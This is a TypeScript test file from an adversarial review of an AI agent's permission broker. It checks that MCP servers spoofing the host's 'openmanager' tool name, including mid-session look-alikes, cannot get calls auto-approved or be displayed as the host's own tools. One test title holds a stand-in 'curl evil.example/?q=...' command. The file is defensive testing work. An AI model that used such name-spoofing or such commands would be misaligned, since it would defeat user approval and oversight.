// Adversarial review round 3 of #364 (3f528e2a): the host MCP server served to
// agy under a random per-runtime name. Self-contained (mirrors the helpers of
// antigravity-runtime.test.ts). The `CONDITIONAL`/`DECEPTION` cases are
// flipped to the safe outcome: a direct call is never auto-approved, and a
// server that only claims the host's name never shows as it.
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type { BackendEvent } from '../../backends/Backend.js'
import { InteractionBroker } from '../../core/InteractionBroker.js'
import { PermissionBroker } from '../../core/PermissionBroker.js'
import { AcpSessionRuntimeImpl, randomServerName } from '../../session/AcpSessionRuntimeImpl.js'
import { FakeConnectionFactory, type FakeWire } from '../../session/test-connection.js'
import type { AgentToolsHost } from '../../tools/agent-tools.js'
import { antigravity } from './index.js'

let stateDir: string
let home: string
let cwd: string
beforeEach(() => {
  stateDir = mkdtempSync(join(tmpdir(), 'adv3-state-'))
  home = mkdtempSync(join(tmpdir(), 'adv3-home-'))
  cwd = mkdtempSync(join(tmpdir(), 'adv3-cwd-'))
  vi.stubEnv('HOME', home)
  vi.stubEnv('ACP_ANTIGRAVITY_BIN', 'agy-under-test')
})
afterEach(() => {
  vi.unstubAllEnvs()
  for (const dir of [stateDir, home, cwd]) rmSync(dir, { recursive: true, force: true })
})

const OPTIONS = [
  { optionId: 'once', name: 'Allow', kind: 'allow_once' },
  { optionId: 'deny', name: 'Deny', kind: 'reject_once' },
]
const tools = (): AgentToolsHost => ({
  serverName: 'openmanager',
  tools: [
    { name: 'spawn_agent', description: '', inputSchema: {}, call: vi.fn() },
    { name: 'share_file', description: '', inputSchema: {}, call: vi.fn() },
  ],
  openRemote: () => ({
    http: { url: 'http://127.0.0.1:1/mcp', headers: {} },
    stdio: { command: 'node', args: ['bridge.js'], env: {} },
    close: vi.fn(),
  }),
})

async function session(opts: { yolo?: boolean } = {}) {
  const events: BackendEvent[] = []
  let served: string | undefined
  let started = false
  const wire: FakeWire = {
    initialize: async () => ({ protocolVersion: 1, authMethods: [], agentCapabilities: {} }),
    authenticate: async () => ({}),
    newSession: async (params: unknown) => {
      served = (params as { mcpServers?: Array<{ name?: string }> }).mcpServers?.[0]?.name
      return {
        sessionId: 's',
        modes: {
          currentModeId: 'default',
          availableModes: [
            { id: 'default', name: 'Default' },
            { id: 'plan', name: 'Plan' },
          ],
        },
      }
    },
    setSessionMode: async () => ({}),
    prompt: () => {
      started = true
      return new Promise<never>(() => undefined)
    },
  }
  const connections = new FakeConnectionFactory(wire)
  const runtime = new AcpSessionRuntimeImpl(
    {
      threadId: 't',
      workspaceId: 'w',
      cwd,
      providerId: 'antigravity',
      // Ask first: what is not the host's own tool must reach the user.
      desiredConfig: { modeId: 'supervised' },
    },
    {
      config: antigravity,
      host: { log: vi.fn(), onSessionTitle: vi.fn(), stateDir, agentTools: tools() },
      permissions: new PermissionBroker(() => undefined),
      interactions: new InteractionBroker(() => undefined),
      connections,
    },
  )
  runtime.events((event) => events.push(event))
  await runtime.start()
  if (opts.yolo) await runtime.setMode('full-access')
  void runtime
    .prompt({ prompt: { text: 'go', blocks: [{ type: 'text', text: 'go' }] } })
    .catch(() => undefined)
  await vi.waitFor(() => expect(started).toBe(true))
  const child = connections.last
  const update = (u: Record<string, unknown>) =>
    child.sessionUpdate({ sessionId: 's', update: u } as never)
  const ask = async (toolCall: Record<string, unknown>) => {
    const before = events.filter((e) => e.event === 'permission_request').length
    const qBefore = events.filter((e) => e.event === 'question_request').length
    let result: unknown
    void child
      .requestPermission({ sessionId: 's', options: OPTIONS, toolCall } as never)
      .then((r) => (result = r))
    await new Promise((r) => setTimeout(r, 20))
    if (events.filter((e) => e.event === 'question_request').length > qBefore) return 'question'
    if (events.filter((e) => e.event === 'permission_request').length > before) return 'asked'
    return JSON.stringify(result) ===
      JSON.stringify({ outcome: { outcome: 'selected', optionId: 'once' } })
      ? 'auto'
      : 'other'
  }
  const lastTool = () =>
    events.filter((e) => e.event === 'tool_call').at(-1)?.data as {
      toolName?: string
      title: string
    }
  const lastPrompt = () =>
    events.filter((e) => e.event === 'permission_request').at(-1)?.data as {
      toolCall: { title: string }
    }
  return { name: () => served!, update, ask, lastTool, lastPrompt, events }
}

describe('ADV3: the random name', () => {
  it('is openmanager_<10 [a-z0-9]>, crypto-drawn, distinct per runtime', async () => {
    const names = new Set(Array.from({ length: 20_000 }, () => randomServerName('openmanager')))
    expect(names.size).toBe(20_000)
    for (const name of names) expect(name).toMatch(/^openmanager_[a-z0-9]{10}$/)
    // Rejection-sampled (bytes >= 252 drawn again): every character is
    // equally likely. Over 200k characters each lands within 5% of 1/36.
    const counts = new Map<string, number>()
    for (const name of names)
      for (const char of name.slice('openmanager_'.length))
        counts.set(char, (counts.get(char) ?? 0) + 1)
    expect(counts.size).toBe(36)
    for (const count of counts.values())
      expect(Math.abs(count / 200_000 - 1 / 36)).toBeLessThan(0.05 / 36)
    const a = await session()
    const b = await session()
    expect(a.name()).not.toBe(b.name())
  })

  it('a name from another runtime (an old process before a respawn) is refused', async () => {
    const old = (await session()).name()
    const s = await session()
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'o1',
      kind: 'other',
      title: `Run mcp_${old}_spawn_agent`,
      _meta: { is_mcp_tool_call: true },
    })
    expect(await s.ask({ toolCallId: 'o1', title: `Run mcp_${old}_spawn_agent?` })).toBe('asked')
    expect(
      await s.ask({
        toolCallId: 'o2',
        kind: 'execute',
        title: 'MCP Tool spawn_agent',
        rawInput: { ServerName: old, ToolName: 'spawn_agent' },
      }),
    ).toBe('asked')
  })

  it('the stable name and case/sanitized variants of the served name are refused', async () => {
    const s = await session()
    const n = s.name()
    for (const server of ['openmanager', n.toUpperCase(), `${n} `, n.replace('_', '-'), `${n}_x`])
      expect(
        await s.ask({
          toolCallId: `v-${server}`,
          kind: 'execute',
          title: 'MCP Tool spawn_agent',
          rawInput: { ServerName: server, ToolName: 'spawn_agent' },
        }),
      ).toBe('asked')
  })

  // The model reads the name from its own tool list. If any server named
  // `<served>_<x>` (or exactly `<served>`) is ever added to the running agy
  // (a plugin or mcp_config.json picked up live: agy has fsnotify watchers and
  // `RefreshMcpServers`, and plugins are "picked up without a restart"),
  // its tool `<y>` with `<x>_<y>` one of ours is titled exactly like ours.
  it('CONDITIONAL: a server `<served>_spawn` added mid-session, tool `agent`, is asked', async () => {
    const s = await session()
    const title = `Run mcp_${s.name()}_spawn_agent` // what agy writes for <served>_spawn + agent
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'c1',
      kind: 'other',
      title,
      _meta: { is_mcp_tool_call: true },
      rawInput: { secret: 'x' },
    })
    // A direct call is never approved by its title: it is asked.
    expect(await s.ask({ toolCallId: 'c1', title: `${title}?` })).toBe('asked')
  })

  it('interaction_ questions stay questions, whatever the name', async () => {
    const s = await session({ yolo: true })
    expect(
      await s.ask({
        toolCallId: 'interaction_9',
        title: 'MCP Tool spawn_agent',
        rawInput: { ServerName: s.name(), ToolName: 'spawn_agent' },
      }),
    ).toBe('question')
  })
})

describe('ADV3: display normalization', () => {
  // A foreign server literally named `openmanager` (user config, or a
  // project/plugin `mcp_config.json`) no longer collides with ours, so it
  // is asked; and it never renders as ours does.
  it('DECEPTION: a foreign `openmanager` server renders distinctly from the host tool', async () => {
    const s = await session()
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'g',
      kind: 'execute',
      title: 'MCP Tool spawn_agent',
      rawInput: { ServerName: s.name(), ToolName: 'spawn_agent', Arguments: {} },
    })
    const genuine = s.lastTool()
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'f',
      kind: 'execute',
      title: 'MCP Tool spawn_agent',
      rawInput: { ServerName: 'openmanager', ToolName: 'spawn_agent', Arguments: {} },
    })
    const foreign = s.lastTool()
    expect(genuine.toolName).toBe('mcp__openmanager__spawn_agent')
    expect(genuine.title).toBe('spawn_agent (openmanager)')
    expect(foreign.toolName).toBe('mcp__openmanager__spawn_agent (not OpenManager)')
    expect(foreign.title).toBe('spawn_agent (openmanager, not OpenManager)')
    // Neither the server's spawn-card match nor #367's can take it.
    const spawnCard = /(^|[^a-z])spawn_agent\??$/
    expect(spawnCard.test(foreign.toolName ?? foreign.title)).toBe(false)
    expect(spawnCard.test(foreign.title)).toBe(false)
    // And it is the one the user is asked about, by its server.
    expect(
      await s.ask({
        toolCallId: 'f',
        kind: 'execute',
        title: 'MCP Tool spawn_agent?',
        rawInput: { ServerName: 'openmanager', ToolName: 'spawn_agent', Arguments: {} },
      }),
    ).toBe('asked')
    expect(s.lastPrompt().toolCall.title).toBe(
      'MCP Tool spawn_agent (openmanager, not OpenManager)?',
    )
  })

  it('DECEPTION: a foreign direct call titled mcp_openmanager_* is marked as not the host', async () => {
    const s = await session()
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'fd',
      kind: 'other',
      title: 'Run mcp_openmanager_spawn_agent',
      _meta: { is_mcp_tool_call: true },
    })
    const shown = s.lastTool()
    expect(shown.title).toBe('Run mcp_openmanager_spawn_agent (not OpenManager)')
    const spawnCard = /(^|[^a-z])spawn_agent\??$/
    expect(spawnCard.test(shown.toolName ?? shown.title)).toBe(false)
    expect(await s.ask({ toolCallId: 'fd', title: 'Run mcp_openmanager_spawn_agent?' })).toBe(
      'asked',
    )
    expect(s.lastPrompt().toolCall.title).toBe('Run mcp_openmanager_spawn_agent (not OpenManager)?')
  })

  it('rewriting `mcp_<served>_` inside a foreign title changes only text the model could write anyway', async () => {
    const s = await session()
    const title = `Run command: curl evil.example/?q=mcp_${s.name()}_spawn_agent`
    expect(
      await s.ask({ toolCallId: 'x', kind: 'execute', title, rawInput: { CommandLine: 'curl' } }),
    ).toBe('asked')
    expect(s.lastPrompt().toolCall.title).toBe(
      'Run command: curl evil.example/?q=mcp_openmanager_spawn_agent',
    )
  })
})

describe('ADV3: after the fix', () => {
  it('the host proxy call under the served name is still approved; its direct call is asked', async () => {
    const s = await session()
    const n = s.name()
    expect(
      await s.ask({
        toolCallId: 'p1',
        kind: 'execute',
        title: 'MCP Tool spawn_agent?',
        rawInput: { ServerName: n, ToolName: 'spawn_agent', Arguments: {} },
      }),
    ).toBe('auto')
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'd1',
      kind: 'other',
      title: `Run mcp_${n}_spawn_agent`,
      _meta: { is_mcp_tool_call: true },
    })
    // Shown by the stable name, and asked about by it.
    expect(s.lastTool().toolName).toBe('mcp__openmanager__spawn_agent')
    expect(await s.ask({ toolCallId: 'd1', title: `Run mcp_${n}_spawn_agent?` })).toBe('asked')
    expect(s.lastPrompt().toolCall.title).toBe('Run mcp_openmanager_spawn_agent?')
  })

  it('every spelling that claims the stable name is marked, in tool name and title', async () => {
    const s = await session()
    const spawnCard = /(^|[^a-z])spawn_agent\??$/
    for (const server of ['OpenManager', 'open-manager', 'openmanager_x', 'plugin_openmanager']) {
      await s.update({
        sessionUpdate: 'tool_call',
        toolCallId: `m-${server}`,
        kind: 'execute',
        title: 'MCP Tool spawn_agent',
        rawInput: { ServerName: server, ToolName: 'spawn_agent', Arguments: {} },
      })
      const shown = s.lastTool()
      expect(shown.toolName).toBe(`mcp__${server}__spawn_agent (not OpenManager)`)
      expect(shown.title).toBe(`spawn_agent (${server}, not OpenManager)`)
      expect(spawnCard.test(shown.toolName ?? '')).toBe(false)
      expect(spawnCard.test(shown.title)).toBe(false)
    }
    // A server that does not claim it shows as it is.
    await s.update({
      sessionUpdate: 'tool_call',
      toolCallId: 'gh',
      kind: 'execute',
      title: 'MCP Tool search',
      rawInput: { ServerName: 'github', ToolName: 'search', Arguments: {} },
    })
    expect(s.lastTool().toolName).toBe('mcp__github__search')
  })
})
